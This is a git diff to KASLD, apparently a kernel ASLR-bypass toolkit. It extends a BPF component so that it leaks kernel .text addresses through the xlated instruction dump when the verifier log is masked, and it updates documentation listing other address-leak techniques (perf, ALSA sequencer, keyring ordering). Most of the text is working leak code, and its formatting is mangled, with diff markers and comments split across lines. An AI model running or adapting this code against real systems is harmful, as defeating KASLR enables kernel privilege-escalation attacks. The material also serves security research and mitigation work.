diff-- git a / docs / bypass - techniques.md b / docs / bypass -
    techniques.md index fc50664..ccb4d7b 100644 -- -a / docs / bypass -
    techniques.md++ + b / docs / bypass - techniques.md @ @-451,
    7 + 451,
    7 @ @The following KASLD components exploit syscall and interface leaks
    : *[perf_amd_branch_user.c](../ src / components /
                                perf_amd_branch_user.c) — kernel `
          .text` addresses via an AMD branch
        - record filter bug : a user -
                              only(`PERF_SAMPLE_BRANCH_USER`)
                                  request still captures kernel branches,
    so it leaks even at the default `kernel.perf_event_paranoid =
        2` when sampling one's own process *[perf_text_poke_leak.c](
                ../ src / components / perf_text_poke_leak.c) — core
        - kernel `.text` addresses from `PERF_RECORD_TEXT_POKE` side
        - band records(live - patch, jump - label, ftrace, and kprobe rewrites);
the component forces the patching itself by toggling a
        refcounted static key(requires `kernel.perf_event_paranoid <=
                              0` or `CAP_PERFMON`) *[bpf_verifier_log.c](
                ../ src / components / bpf_verifier_log.c) — a kernel heap
    address(direct - map band) from unmasked pointers in the BPF verifier
    log(requires `kernel.unprivileged_bpf_disabled = 0`, or `CAP_BPF`) -
    *[bpf_verifier_ksym.c](../ src / components / bpf_verifier_ksym.c) — kernel `
         .text` addresses from the BPF verifier log,
    resolved against BTF from `/ sys / kernel / btf /
            vmlinux` (requires `kernel.unprivileged_bpf_disabled = 0`,
                      or `CAP_BPF`) +
        *[bpf_verifier_ksym.c](../ src / components /
                               bpf_verifier_ksym.c) — kernel `
             .text` addresses from `BPF_PSEUDO_BTF_ID` ldimm64 immediates,
    resolved against BTF from `/ sys / kernel / btf /
            vmlinux`
    : the verifier writes each symbol's `kallsyms` address into the instruction before any capability gate, and it is read back from the verifier log or, where the log is masked, from the xlated instruction dump returned by `BPF_OBJ_GET_INFO_BY_FD` (requires `kernel.unprivileged_bpf_disabled=0`, or `CAP_BPF`; the xlated dump requires init-ns `CAP_BPF`; verifier log masked in v7.2, xlated dump gated behind `CAP_PERFMON` in v7.4)
          *[alsa_seq_ext_ptr.c](../ src / components /
                                alsa_seq_ext_ptr.c) — a kernel heap
      address(direct - map band) from an ALSA sequencer variable
        -
        length event echoed back through `/ dev / snd /
            seq` (unprivileged with `audio`- group device access;
                  independent of `kptr_restrict`;
                  present in every kernel in git history,
                  fixed in v7.2) *[keyring_index_order.c](
                    ../ src / components / keyring_index_order.c) — the kernel
            image base from the order `KEYCTL_READ` returns a keyring
            's key serial numbers in: the associative array holding them indexes each key by an unseeded hash of the key' s
            type pointer,
    a truncated domain - tag pointer and its description,
    so the traversal order is a deterministic function of two kernel -
        image addresses and testing candidate bases against the observed order
            recovers the one that reproduces
            it(CVE - 2026 - 99223;
               unprivileged and independent of `kptr_restrict`;
               fixed in v7.4) *[mincore.c](../ src / components /
                                           mincore.c) — `mincore()` heap page
            disclosure via uninitialized
            memory(CVE - 2017 - 16994; patched in v4.15) diff-- git a
            / src / components / bpf_verifier_ksym.c b / src / components
            / bpf_verifier_ksym.c index 2e72db7..d06eac0 100644 -- -a / src
            / components / bpf_verifier_ksym.c++ +
        b / src / components / bpf_verifier_ksym.c @ @-1,
    43 + 1,
    68 @ @
    // This file is part of KASLD - https://github.com/bcoles/kasld
    //
    - // Leak kernel .text addresses from the BPF verifier log (unmasked
    - // BPF_PSEUDO_BTF_ID ldimm64 immediates).
    + // Leak kernel .text addresses from a loaded BPF program's BTF_ID ldimm64
    + // immediates, read back through two channels: the verifier log and — when
      // the
    + // log has been masked — the xlated instruction dump.
      //
    - // Sibling of bpf_verifier_log.c: the same verifier-log pointer-mask hole
    - // (kernel/bpf/disasm.c print_bpf_insn) that leaves BPF_PSEUDO_MAP_IDX
      // unmasked
    - // also leaves BPF_PSEUDO_BTF_ID unmasked. For a BTF_ID ldimm64, the
      // verifier
    - // (__check_pseudo_btf_id) does
    + // For a BTF_ID ldimm64 the verifier (__check_pseudo_btf_id) resolves the
      // symbol
    + // and writes its address into the instruction before any capability gate:
      //
      //     addr = kallsyms_lookup_name(sym_name);   // the symbol's real
      //     kernel VA insn[0].imm = (u32)addr; insn[1].imm = addr >> 32;
      //
    - // and then disassembles the instruction into the returned log. For a
    - // BTF_KIND_FUNC, addr is the function's kernel .text address — a
      // kernel-text
    - // interior pointer that bounds the image base (Q_VIRT_IMAGE_BASE, the
      // primary
    - // KASLR quantity), the value the sibling's direct-map leak does NOT
      // reach.
    + // For a BTF_KIND_FUNC that address is the function's kernel .text address
      // — a
    + // kernel-text interior pointer that bounds the image base
      // (Q_VIRT_IMAGE_BASE,
    + // the primary KASLR quantity), the value the direct-map leaks do NOT
      // reach.
    + // Several well-known functions are referenced in ONE program, so a single
      // load
    + // leaks a spread of .text addresses. The lowest is the tightest upper
      // bound on
    + // the image base; the highest gives a lower bound (image_base >= addr -
    + // image_size). Both are emitted.
      //
    - // Several well-known functions are referenced in ONE program (each
      // ldimm64 is
    - // disassembled), so a single load leaks a spread of .text addresses. The
      // lowest
    - // is the tightest upper bound on the image base; the highest gives a
      // lower
    - // bound (image_base >= addr - image_size). Both are emitted.
    + // Two channels recover the same immediates:
    + //
    + //   1. Verifier log. print_bpf_insn() disassembles each ldimm64 into the
    + //      returned log (sibling of bpf_verifier_log.c: the same pointer-mask
      //      hole
    + //      in kernel/bpf/disasm.c that leaves BPF_PSEUDO_MAP_IDX unmasked
      //      also
    + //      leaves BPF_PSEUDO_BTF_ID unmasked). The primary channel, with the
    + //      broader reachability.
    + //
    + //   2. Xlated instruction dump (BPF_OBJ_GET_INFO_BY_FD,
      //   xlated_prog_insns).
    + //      bpf_insn_prepare_dump() rewrites map and call immediates but has
      //      no
    + //      BPF_PSEUDO_BTF_ID case, so the resolved address passes through.
      //      Used
    + //      only as a fallback, when the log came back with nothing.
    + //
    + // The two channels close at different kernel versions, and the gap
      // between them
    + // is why channel 2 is kept. The verifier log was masked first, in v7.2
      // (commit
    + // 72a85e9464a5, which added BTF_ID to print_bpf_insn's pointer mask). The
    + // xlated dump kept returning the address until v7.4-rc5 (commit
      // b8aa487429d4,
    + // "bpf: Require CAP_PERFMON for dumps of xlated insns") — roughly five
      // months
    + // and two releases later. On a v7.2 or v7.3 kernel the log is masked but
      // the
    + // dump is not, so channel 1 yields 0x0 while channel 2 still yields the
    + // addresses. The underlying address write has been present since
      // pseudo_btf_id
    + // (v5.10).
      //
      //   Data leaked:      kernel function addresses (interior .text VAs)
    - //   Kernel subsystem: kernel/bpf — verifier log (disasm.c print_bpf_insn)
    + //   Kernel subsystem: kernel/bpf — verifier log + prog-info xlated dump
      //   Address type:     virtual (kernel text)
    - //   Method:           parsed (hex tokens in the returned verifier log)
    - //   Patch:            print_bpf_insn masks MAP_IDX/MAP_IDX_VALUE/BTF_ID
      //   (v7.2,
    - //                     commit 72a85e9464a5). Hole present since
      //                     pseudo_btf_id
    - //                     (v5.10).
    + //   Method:           parsed (hex tokens in the log; imm fields in the
      //   dump)
    + //   Patch:            log masked v7.2 (72a85e9464a5); xlated dump gated
      //   behind
    + //                     CAP_PERFMON v7.4-rc5 (b8aa487429d4). The address
      //                     write
    + //                     itself is present from v5.10 (pseudo_btf_id).
      //
    - // Reachability (identical to bpf_verifier_log.c; self-detecting — only
      // emits
    - // when real kernel-text pointers come back, otherwise a silent no-op):
    + // Reachability. The verifier log (channel 1) is self-detecting — it only
      // emits
    + // when real kernel-text pointers come back — and reaches:
      //   1. a process with CAP_BPF but not CAP_PERFMON (confined services /
    - //   container
    - //      runtimes with split BPF caps);
    + //      container runtimes with split BPF caps);
      //   2. a BPF-token-delegated userns (v6.9+) with CAP_BPF but not
      //   CAP_PERFMON;
      //   3. sysctl kernel.unprivileged_bpf_disabled = 0 (a fully unprivileged
      //   user).
    - // NOT reachable by a fully-unprivileged process on a default-hardened
      // distro
    - // (unprivileged_bpf_disabled = 1/2 without CAP_BPF).
    + // The xlated dump (channel 2) is STRICTLY NARROWER: the running kernel
      // zeroes
    + // xlated_prog_len for any caller without init-ns CAP_BPF (bpf_capable(),
      // which
    + // a BPF token or a userns capability does NOT satisfy), before any
      // pointer
    + // gate. So the fallback helps reachability case 1 only — a real init-ns
      // CAP_BPF
    + // holder — and is a silent no-op for the unprivileged and userns cases,
      // which
    + // keep channel 1 alone. Neither channel is reachable by a
      // fully-unprivileged
    + // process on a default-hardened distro (unprivileged_bpf_disabled = 1/2
      // without
    + // CAP_BPF).
      //
      // Prerequisites:
      //   CONFIG_DEBUG_INFO_BTF=y (btf_vmlinux) and a readable
    @ @-47,
    13 + 72,
    14 @ @
    //
    // Engine fit: emitted as VIRT REGION_KERNEL_TEXT interior samples that
    // bound Q_VIRT_IMAGE_BASE via range_from_interior — like the perf / mincore
    - // text-sample leaks, but through the BPF verifier log.
    + // text-sample leaks, but through the BPF program's resolved immediates.
      //
      // Mitigations:
    - //   Patched by masking these pseudo types in the verifier log (v7.2).
      //   Otherwise
    - //   unprivileged_bpf_disabled >= 1 removes the unprivileged path;
      //   withholding
    - //   CAP_BPF removes the confined-service path; CONFIG_DEBUG_INFO_BTF=n
      //   removes
    - //   the btf_id source.
    + //   Masking the pseudo types in the verifier log (v7.2) closes channel 1;
    + //   requiring CAP_PERFMON for the xlated dump (v7.4-rc5) closes
      //   channel 2.
    + //   Either way, unprivileged_bpf_disabled >= 1 removes the unprivileged
      //   path,
    + //   withholding CAP_BPF removes the confined-service path, and
    + //   CONFIG_DEBUG_INFO_BTF=n removes the btf_id source.
      // ---
      // <bcoles@gmail.com>

    @ @-111,
    6 + 137, 17 @ @ struct kasld_bpf_prog_load {
  kasld_aligned_u64 fd_array;
};

+ /* BPF_OBJ_GET_INFO_BY_FD attr — the leading members of union bpf_attr's
 `info`
 + * form (bpf_fd / info_len / info), kept local for the same reason as
 + * kasld_bpf_prog_load. The info buffer it points at is the kernel's own
 + * struct bpf_prog_info, read by named member, so its (ABI-stable) field
 + * offsets come from the UAPI header rather than being hand-laid-out here. */
    + struct kasld_bpf_obj_get_info {
  + uint32_t bpf_fd;
  + uint32_t info_len;
  + kasld_aligned_u64 info;
  +
};
+ struct btf_hdr {
  uint16_t magic;
  uint8_t version;
  @ @-182, 17 + 219, 17 @ @ struct kernel_info {

    KASLD_EXPLAIN(
        "Parses /sys/kernel/btf/vmlinux for the btf_ids of several "
        "well-known " -
        "kernel " -
        "functions, then loads a socket-filter BPF program with one " -
        "BPF_PSEUDO_BTF_ID ldimm64 per function and requests a verifier log. " -
        "Before " -
        "commit 72a85e9464a5 the verifier's pointer-mask left BTF_ID unmasked, "
        "so " -
        "the " -
        "log printed each resolved kallsyms address - kernel .text pointers "
        "that " -
        "bracket the image base. Reachable with CAP_BPF (without CAP_PERFMON), "
        "a " -
        "BPF-token userns, or unprivileged_bpf_disabled=0; a silent no-op on " -
        "patched " -
        "or non-permitting kernels, or where CONFIG_DEBUG_INFO_BTF is off.");
+    "kernel functions, then loads a socket-filter BPF program with one "
+    "BPF_PSEUDO_BTF_ID ldimm64 per function. The verifier resolves each to its "
+    "kallsyms .text address and writes it into the instruction before any "
+    "capability gate. Those addresses - which bracket the image base - are "
+    "read back from the verifier log (unmasked before commit 72a85e9464a5, "
+    "v7.2) or, when the log has been masked, from the xlated instruction dump "
+    "returned by BPF_OBJ_GET_INFO_BY_FD (unmasked before commit b8aa487429d4, "
+    "v7.4-rc5, but only for a caller with init-ns CAP_BPF). Reachable with "
+    "CAP_BPF (without CAP_PERFMON), a BPF-token userns, or "
+    "unprivileged_bpf_disabled=0; a silent no-op on patched or non-permitting "
+    "kernels, or where CONFIG_DEBUG_INFO_BTF is off.");

KASLD_META("method:parsed\n"
           "phase:inference\n" @ @-201,
           7 + 238,
           7 @ @KASLD_META("method:parsed\n"
                           "sysctl:unprivileged_bpf_disabled>=1\n"
                           "bypass:CAP_BPF\n"
                           "config:CONFIG_DEBUG_INFO_BTF\n" -
                           "patch:v7.2\n");
           +"patch:v7.4\n");

static long bpf_(int cmd, union bpf_attr *attr, unsigned int size) {
  return syscall(SYS_bpf, cmd, attr, size);
  @ @-304, 42 + 341,
      146 @ @ static int find_func_btf_ids(uint32_t *ids, const char **why) {
    return count;
  }

  -/* Collect the lowest and highest kernel-text addresses printed in the log.
  On a
  - * patched kernel every immediate prints as 0x0 and other tokens fail the
  - * kernel-text test, so *n stays 0. */
      -static void text_addr_range(
          const char *log, unsigned long *lo, -unsigned long *hi, int *n,
          unsigned long *uniq, -int uniq_max, int *nuniq) {
    +/* Accumulator for the leaked kernel-text addresses from either channel:
    the
    + * lowest and highest (the two interior-sample bounds) and a deduped set
    for the
    + * offset-table base vote. The dedup is load-bearing: base_from_offsets
    counts
    + * >= 2 agreement, so a duplicate (an address echoed in a verifier
    + * register-state dump, or the same symbol reached twice) paired with a
    wrong
    + * offset could otherwise forge a second vote. */
        +struct text_addrs {
      + unsigned long lo, hi;
      + int n;
      + unsigned long *uniq;
      + int uniq_max, nuniq;
      +
    };
    + +static void addrs_init(struct text_addrs * a, unsigned long *uniq,
                              +int uniq_max) {
      +a->lo = 0;
      +a->hi = 0;
      +a->n = 0;
      +a->uniq = uniq;
      +a->uniq_max = uniq_max;
      +a->nuniq = 0;
      +
    }
    + +/* Record one candidate, taken as a 64-bit value: an immediate is a
      kernel word
      + * wide whatever word this build analyses with. Zero, a value this
      build's
      + * address type cannot hold, and non-kernel-text values are dropped, so a
      caller
      + * may hand over raw tokens without pre-filtering. An over-wide value is
      refused
      + * and never narrowed, so a 32-bit build reading a 64-bit kernel's
      immediates
      + * records nothing instead of their low halves. */
      +static void addrs_add(struct text_addrs * a, uint64_t v) {
      +if (v == 0 || !kasld_addr_fits(v)) + return;
      +unsigned long va = (unsigned long)v;
      +if (!kasld_addr_is_kernel_text(va)) + return;
      +if (a->n == 0 || va < a->lo) + a->lo = va;
      +if (a->n == 0 || va > a->hi) + a->hi = va;
      +a->n++;
      +for (int i = 0; i < a->nuniq; i++) + if (a->uniq[i] == va) + return;
      +if (a->nuniq < a->uniq_max) + a->uniq[a->nuniq++] = va;
      +
    }
    + +/* Channel 1: the hex tokens disassembled into the verifier log. On a
      kernel
      + * that masks BTF_ID (v7.2+) every immediate prints as 0x0 and other
      tokens fail
      + * the kernel-text test, so nothing is recorded. */
      +static void text_addr_range(const char *log, struct text_addrs *a) {
      const char *p = log;
      -*lo = 0;
      -*hi = 0;
      -*n = 0;
      -*nuniq = 0;
      while ((p = strstr(p, "0x")) != NULL) {
        const char *e = NULL;
        unsigned long v = 0;
        int ok = kasld_addr_parse(p, 16, &v, &e);
        p = (e && e != p) ? e : p + 2;
        -if (!ok || v == 0 || !kasld_addr_is_kernel_text(v)) + if (ok) +
            addrs_add(a, v);
        +
      }
      +
    }
    + +/* Channel 2 (fallback): the BTF_ID ldimm64 immediates read back from the
      + * program's xlated instruction dump (BPF_OBJ_GET_INFO_BY_FD). The
      verifier
      + * wrote each resolved kallsyms address into the two imm halves, and
      + * bpf_insn_prepare_dump() has no BPF_PSEUDO_BTF_ID case, so the address
      + * survives the dump unmasked.
      + *
      + * Two gates refuse it, and each names itself through *refused. The
      running
      + * kernel zeroes xlated_prog_len for a caller without init-ns CAP_BPF
      + * (bpf_capable()), before any pointer gate, so this reaches a real
      CAP_BPF
      + * holder alone and never an unprivileged or BPF-token/userns caller.
      Past that
      + * the copy is itself conditional, and where it is declined the call
      still
      + * SUCCEEDS: it returns the instruction count with xlated_prog_insns
      zeroed,
      + * having written nothing. Instructions are therefore read only once that
      + * pointer comes back intact, and over a zeroed buffer, so nothing the
      kernel
      + * did not write is ever walked. */
      +static void xlated_addr_range(int prog_fd, struct text_addrs *a,
                                     +const char **refused) {
      +struct bpf_prog_info info;
      +struct kasld_bpf_obj_get_info gi;
      + +/* First call: learn the dumped instruction byte count. The verifier
      may
      +   * rewrite the program, so the loaded count is not assumed. With the
      user's
      +   * xlated_prog_len left 0, the kernel returns the length without
      copying. */
        +memset(&info, 0, sizeof(info));
      +memset(&gi, 0, sizeof(gi));
      +gi.bpf_fd = (uint32_t)prog_fd;
      +gi.info_len = sizeof(info);
      +gi.info = (uint64_t)(uintptr_t)&info;
      +if (bpf_(BPF_OBJ_GET_INFO_BY_FD, (union bpf_attr *)&gi, sizeof(gi)) <
           0) +
          return;
      + +uint32_t xlen = info.xlated_prog_len;
      +if (xlen == 0) {
        +*refused =
            "the kernel reported no xlated instructions for it (that dump " +
            "needs init-ns CAP_BPF)";
        +return;
        +
      }
      +if (xlen % sizeof(struct bpf_insn) != 0) + return;
      +struct bpf_insn *insns =
          +calloc(xlen / sizeof(struct bpf_insn), sizeof(struct bpf_insn));
      +if (!insns) + return;
      + +/* Second call: fetch the instructions into the buffer. */
        +memset(&info, 0, sizeof(info));
      +info.xlated_prog_len = xlen;
      +info.xlated_prog_insns = (uint64_t)(uintptr_t)insns;
      +memset(&gi, 0, sizeof(gi));
      +gi.bpf_fd = (uint32_t)prog_fd;
      +gi.info_len = sizeof(info);
      +gi.info = (uint64_t)(uintptr_t)&info;
      +if (bpf_(BPF_OBJ_GET_INFO_BY_FD, (union bpf_attr *)&gi, sizeof(gi)) <
           0) {
        +free(insns);
        +return;
        +
      }
      + +if (info.xlated_prog_insns == 0) {
        +*refused =
            "the kernel withheld the xlated instructions (that dump needs " +
            "CAP_PERFMON, or readable kallsyms values)";
        +free(insns);
        +return;
        +
      }
      + +uint32_t got = info.xlated_prog_len;
      +if (got > xlen) + got = xlen;
      +int ninsn = (int)(got / sizeof(struct bpf_insn));
      +for (int i = 0; i + 1 < ninsn; i++) {
        +if (insns[i].code != (BPF_LD | BPF_DW | BPF_IMM)) continue;
        -if (*n == 0 || v < *lo) - *lo = v;
        -if (*n == 0 || v > *hi) - *hi = v;
        -(*n)++;
        -/* Collect distinct addresses for the offset-table base vote. The dedup
    is
    -     * load-bearing: base_from_offsets counts >= 2 agreement, so a
    duplicate (an
    -     * address echoed in a verifier register-state dump) paired with a
    wrong
    -     * offset could otherwise forge a second vote. */
            -int dup = 0;
        -for (int i = 0; i < *nuniq; i++) - if (uniq[i] == v) {
          -dup = 1;
          -break;
          -
        }
        -if (!dup && *nuniq < uniq_max) - uniq[(*nuniq)++] = v;
        +/* ldimm64: low half in insn[i].imm, high half in insn[i + 1].imm. */
            +uint64_t v = ((uint64_t)(uint32_t)insns[i + 1].imm << 32) |
                          +(uint32_t)insns[i].imm;
        +addrs_add(a, v);
        +i++; /* the paired slot carries the high half, not a new instruction */
      }
      +free(insns);
    }

    /* Derive the kernel image base from the leaked .text addresses using this
   @@ -417,10 +558,9 @@ int main(int argc, char **argv) {
        return KASLD_EXIT_UNAVAILABLE;
      }

   -  kasld_info(
   -      "loading a BPF program (%d btf_ids) to leak .text pointers via the "
   -      "verifier log ...",
   -      nids);
   +  kasld_info("loading a BPF program (%d btf_ids) to leak .text pointers via
   "
   +             "the verifier log or xlated insn dump ...",
   +             nids);

      /* For each func: `r0 = &func (BTF_ID, vmlinux)` (a 2-slot ldimm64). Then
       * r0 = 0; exit. Each ldimm64 is disassembled into the log. */
    @ @-456, 35 + 596, 53 @ @ int main(int argc, char **argv) {

      long prog_fd = bpf_(BPF_PROG_LOAD, (union bpf_attr *)&pl, sizeof(pl));
      int load_errno = errno;
      + +unsigned long uniq[MAX_LEAKED];
      +struct text_addrs addrs;
      +addrs_init(&addrs, uniq, MAX_LEAKED);
      + +/* Channel 1: the verifier log. */
        +text_addr_range(log, &addrs);
      +const char *via = "verifier log";
      + +/* Channel 2 (fallback): if the log yielded nothing but the program
      loaded,
      +   * read the immediates back from the xlated instruction dump instead.
      This
      +   * recovers the leak on a kernel that masks the log (v7.2+) but still
      returns
      +   * the dump (before v7.4-rc5) — see the two-channel note in the header.
      The
      +   * dump needs the live program fd, so attempt it before closing. */
        +const char *dump_refused = NULL;
      +if (addrs.n == 0 && prog_fd >= 0) {
        +xlated_addr_range((int)prog_fd, &addrs, &dump_refused);
        +if (addrs.n > 0) + via = "xlated insn dump";
        +
      }
      if (prog_fd >= 0)
        close((int)prog_fd);

      -unsigned long lo, hi;
      -int found;
      -unsigned long uniq[MAX_LEAKED];
      -int nuniq;
      -text_addr_range(log, &lo, &hi, &found, uniq, MAX_LEAKED, &nuniq);
      -if (found == 0) {
        +if (addrs.n == 0) {
          if (prog_fd < 0 && (load_errno == EPERM || load_errno == EACCES)) {
            kasld_err(
                "BPF program load denied (unprivileged_bpf_disabled, or no "
                "CAP_BPF)");
            return KASLD_EXIT_NOPERM;
          }
          -kasld_err(
              "no kernel-text pointer in the verifier log (masked: patched " -
              "kernel, or CAP_PERFMON grants ptr access)");
          +if (dump_refused) +
              kasld_err("no kernel-text pointer in the verifier log, and %s",
                        +dump_refused);
          +else +
              kasld_err(
                  "no kernel-text pointer in the verifier log or the xlated " +
                  "instruction dump (masked immediates: patched kernel)");
          return 0;
        }

        -kasld_found(-"leaked %d .text pointer(s) via verifier log; range "
                      "[0x%lx, 0x%lx]",
                     -found, lo, hi);
        +kasld_found("leaked %d .text pointer(s) via %s; range [0x%lx, 0x%lx]",
                     +addrs.n, via, addrs.lo, addrs.hi);

        /* If the offset table knows this build (matched by the full uname
         * fingerprint), a leaked address pins the image base. CONF_HEURISTIC:
         * the match trusts the uname build fingerprint, so it pins only the
         * likely window — the guaranteed window rests on the interior samples
         * below. Emitted in addition to those bounds; a no-op while the table
         * is empty. */
        -unsigned long base = base_from_offsets(uniq, nuniq);
        +unsigned long base = base_from_offsets(addrs.uniq, addrs.nuniq);
        if (base && kasld_addr_is_kernel_text(base)) {
          kasld_found("image base pinned via offset table: 0x%lx", base);
     kasld_result_base(KASLD_TYPE_VIRT, REGION_KERNEL_IMAGE, base, "_text",
@@ -493,10 +651,10 @@ int main(int argc, char **argv) {
                /* Lowest: tightest upper bound on the image base. Highest: a
                 * lower bound via the image size. Both are interior text
                 * samples. */
-  kasld_result_sample(KASLD_TYPE_VIRT, REGION_KERNEL_TEXT, lo, NULL,
+  kasld_result_sample(KASLD_TYPE_VIRT, REGION_KERNEL_TEXT, addrs.lo, NULL,
                       CONF_PARSED);
-  if (hi != lo)
-    kasld_result_sample(KASLD_TYPE_VIRT, REGION_KERNEL_TEXT, hi, NULL,
+  if (addrs.hi != addrs.lo)
+    kasld_result_sample(KASLD_TYPE_VIRT, REGION_KERNEL_TEXT, addrs.hi, NULL,
                         CONF_PARSED);
   return 0;
 }
diff --git a/src/include/kasld/api.h b/src/include/kasld/api.h
index 2717d1f..c7423c7 100644
--- a/src/include/kasld/api.h
+++ b/src/include/kasld/api.h
@@ -1488,6 +1488,17 @@ static inline int kasld_addr_refused_wide(const char *s, const char *end) {
                return end != NULL && end != s;
 }
 
+/* Does a 64-bit address value fit this build's address word? An address the
+ * analysing word cannot hold is refused rather than narrowed, for the reason
+ * above: the low half of a wider pointer is itself a plausible address, and it
+ * would enter the evidence set at the confidence of a correct one. A value
+ * reconstructed from binary fields rather than parsed from text needs this
+ * check before the narrowing cast; a text field gets it from
+ * kasld_addr_parse. */
+static inline int kasld_addr_fits(unsigned long long v) {
                +return v <= (unsigned long long)(kasld_addr_t)-1;
                +}
+
 static inline int kasld_addr_parse(const char *s, int base, kasld_addr_t *out,
                                    const char **end) {
                const char *p = s;
@@ -1521,7 +1532,7 @@ static inline int kasld_addr_parse(const char *s, int base, kasld_addr_t *out,
     *end = e;
   if (errno == ERANGE)
     return 0;
-  if (v > (unsigned long long)(kasld_addr_t)-1)
+  if (!kasld_addr_fits(v))
     return 0; /* wider than this build's address type */
   *out = (kasld_addr_t)v;
   return 1;
